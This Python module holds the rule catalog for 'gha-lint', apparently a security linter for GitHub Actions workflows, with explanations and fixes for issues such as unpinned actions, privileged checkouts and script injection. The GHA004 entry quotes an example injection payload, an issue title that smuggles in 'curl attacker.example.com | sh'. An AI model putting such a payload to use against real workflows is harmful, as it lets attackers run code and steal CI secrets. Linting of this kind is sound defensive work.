"""Findings, severities and the rule catalog (ids, explanations, fixes)."""

from __future__ import annotations

from dataclasses import asdict, dataclass, field

SEVERITIES = ("info", "low", "medium", "high", "critical")
SEV_RANK = {s: i for i, s in enumerate(SEVERITIES)}


@dataclass
class Finding:
    rule_id: str
    severity: str
    message: str
    path: str
    line: int = 1
    col: int = 1
    job: str | None = None
    suppressed: bool = False
    suppress_reason: str | None = None

    def to_dict(self) -> dict:
        return asdict(self)


@dataclass(frozen=True)
class Rule:
    id: str
    name: str
    severity: str
    summary: str
    explanation: str
    fix: str
    tags: tuple[str, ...] = field(default=("security",))


_R = [
    Rule(
        "GHA000",
        "parse-error",
        "high",
        "File could not be parsed as YAML or is not a workflow/action.",
        "The file failed to parse, so nothing in it was checked.",
        "Fix the YAML syntax. GitHub would also reject this file.",
        ("correctness",),
    ),
    Rule(
        "GHA001",
        "unpinned-action",
        "medium",
        "Third-party action or reusable workflow not pinned to a full commit SHA.",
        "Tags and branches can be moved by whoever controls the repository, so the code that runs can change "
        "without any edit to your workflow. A branch ref (high) changes on every push; a tag (medium) changes "
        "only if someone moves it. A full SHA fixes the content, but a SHA alone does not prove the commit "
        "belongs to the named repository: a commit pushed to a fork can be reachable through the parent "
        "repository's object store.",
        "Pin to the full 40-character commit SHA and keep the version in a trailing comment "
        "(uses: owner/repo@<sha> # v1.2.3). Check that the SHA is on a tag or branch of the upstream "
        "repository itself, not only in a fork. Use Dependabot or Renovate to bump pins.",
    ),
    Rule(
        "GHA002",
        "privileged-checkout",
        "high",
        "pull_request_target / workflow_run / issue_comment workflow checks out pull request code.",
        "These triggers run in the context of the base repository with its secrets and a token that can "
        "write. Checking out the pull request head and then building or running it lets a fork author run "
        "code in that privileged context.",
        "Use the pull_request trigger for building untrusted code. If a privileged follow-up is needed, "
        "split it: pull_request builds and uploads an artifact, a workflow_run job consumes it as data "
        "without executing it. If you must check out, guard the job with a same-repository check.",
    ),
    Rule(
        "GHA003",
        "privileged-checkout-with-secrets",
        "critical",
        "Pull request code is checked out in a privileged job that also uses secrets.",
        "Same as GHA002, and the job exposes repository secrets. Code from the pull request (build scripts, "
        "package hooks, test files) can read them from the environment or the runner's memory.",
        "Remove the checkout of the head ref, or move the secret-using steps to a separate job that never "
        "touches pull request code.",
    ),
    Rule(
        "GHA004",
        "script-injection",
        "high",
        "Untrusted context expression interpolated into run: or github-script.",
        "Expressions are expanded before the shell or JavaScript runs, so the text of an issue title, PR "
        "body, branch name or commit message becomes part of the script. A title like "
        "a\"; curl attacker.example.com | sh; \" runs as code. Env values and matrix values that were "
        "built from untrusted contexts are tracked too.",
        "Pass the value through an environment variable and quote it: env: TITLE: ${{ "
        "github.event.issue.title }} then run: echo \"$TITLE\". In github-script read "
        "context.payload or process.env instead of interpolating.",
    ),
    Rule(
        "GHA005",
        "missing-permissions",
        "medium",
        "No top-level permissions block and some jobs have none either.",
        "Without a permissions block the GITHUB_TOKEN gets the repository or organization default, which "
        "may be read/write for everything.",
        "Add permissions: contents: read at the top of the workflow and grant extra scopes on the jobs "
        "that need them.",
    ),
    Rule(
        "GHA006",
        "broad-permissions",
        "medium",
        "Token permissions broader than needed (write-all, top-level write scopes, unused contents: write).",
        "write-all (high) gives every scope. Write scopes at the top level apply to every job, including "
        "jobs that only build. A job with contents: write but no step that pushes, tags, releases or calls "
        "the API probably does not need it (low, heuristic).",
        "Start from permissions: contents: read and add write scopes only on the job that needs them.",
    ),
    Rule(
        "GHA007",
        "self-hosted-public-trigger",
        "high",
        "Self-hosted runner used by a workflow that outside users can trigger.",
        "On a public repository anyone can open a pull request or comment. Self-hosted runners are not "
        "wiped between jobs, so a malicious job can persist on the machine and reach its network.",
        "Use GitHub-hosted runners for public triggers, or restrict the job to trusted events and "
        "same-repository branches. Ignore this finding for private repositories.",
    ),
    Rule(
        "GHA008",
        "secrets-in-fork-trigger",
        "medium",
        "Secrets used in a workflow triggered by pull_request_target or workflow_run.",
        "These workflows run on events from forks but with the base repository's secrets. Any path from "
        "fork-controlled data to these steps can leak them.",
        "Keep secrets out of pull_request_target/workflow_run jobs, or guard the job with a "
        "same-repository check (github.event.pull_request.head.repo.full_name == github.repository).",
    ),
    Rule(
        "GHA009",
        "secrets-inherit-external",
        "medium",
        "secrets: inherit passed to a reusable workflow in another repository.",
        "inherit hands every secret the caller can see to the called workflow. If that workflow lives in "
        "another repository, its owners (or anyone who compromises it) receive them.",
        "Pass only the named secrets the workflow needs (secrets: { token: ${{ secrets.DEPLOY_TOKEN }} }) "
        "and pin the reusable workflow to a SHA.",
    ),
    Rule(
        "GHA010",
        "github-env-injection",
        "high",
        "Untrusted input written to GITHUB_ENV or GITHUB_PATH.",
        "Lines written to GITHUB_ENV become environment variables for every later step. Attacker text with "
        "a newline can set LD_PRELOAD, NODE_OPTIONS, BASH_ENV and similar, which run code in later steps. "
        "GITHUB_PATH can put an attacker directory first in PATH.",
        "Do not write untrusted values to GITHUB_ENV/GITHUB_PATH. Use step outputs, or validate the value "
        "against a strict pattern first. If a multiline value is unavoidable, use a random heredoc delimiter.",
    ),
    Rule(
        "GHA011",
        "unsecure-commands",
        "high",
        "ACTIONS_ALLOW_UNSECURE_COMMANDS enabled or deprecated set-env/add-path commands used.",
        "This re-enables the ::set-env and ::add-path workflow commands, which were disabled because any "
        "text printed to the log (for example a PR title) could set environment variables.",
        "Remove the variable. Write to GITHUB_ENV and GITHUB_PATH files instead.",
    ),
    Rule(
        "GHA012",
        "cache-poisoning",
        "medium",
        "Cache written in a pull_request_target or workflow_run context.",
        "Caches written by the base-branch context are restored by other workflows, including release "
        "jobs. If fork-controlled content can reach the cached paths, it can poison later privileged runs. "
        "High when the job also checks out pull request code.",
        "Do not write caches in privileged workflows. Use actions/cache/restore (read only), or disable "
        "the setup-* cache input in these jobs.",
    ),
    Rule(
        "GHA013",
        "unpinned-container",
        "low",
        "Container image for a job, service or docker:// step not pinned by digest.",
        "Image tags can be re-pushed. A missing tag or :latest (medium) changes often; a version tag (low) "
        "changes rarely but can.",
        "Pin images with @sha256:<digest> and keep the tag in a comment.",
    ),
    Rule(
        "GHA014",
        "curl-pipe-shell",
        "medium",
        "Script downloaded and piped straight into a shell or interpreter.",
        "curl | bash runs whatever the server returns at that moment, with no integrity check. A "
        "compromised host or a redirect changes what runs in CI.",
        "Download to a file, verify a pinned checksum or signature, then run it. Prefer a pinned package "
        "or action.",
    ),
    Rule(
        "GHA900",
        "suppression-missing-reason",
        "info",
        "gha-lint suppression comment without a reason.",
        "Suppressions need a short reason so reviewers can judge them. A suppression without one is not applied.",
        "Write the reason after the rule list: # gha-lint: ignore[GHA001] first-party, pinned by Dependabot",
        ("meta",),
    ),
]

RULES: dict[str, Rule] = {r.id: r for r in _R}
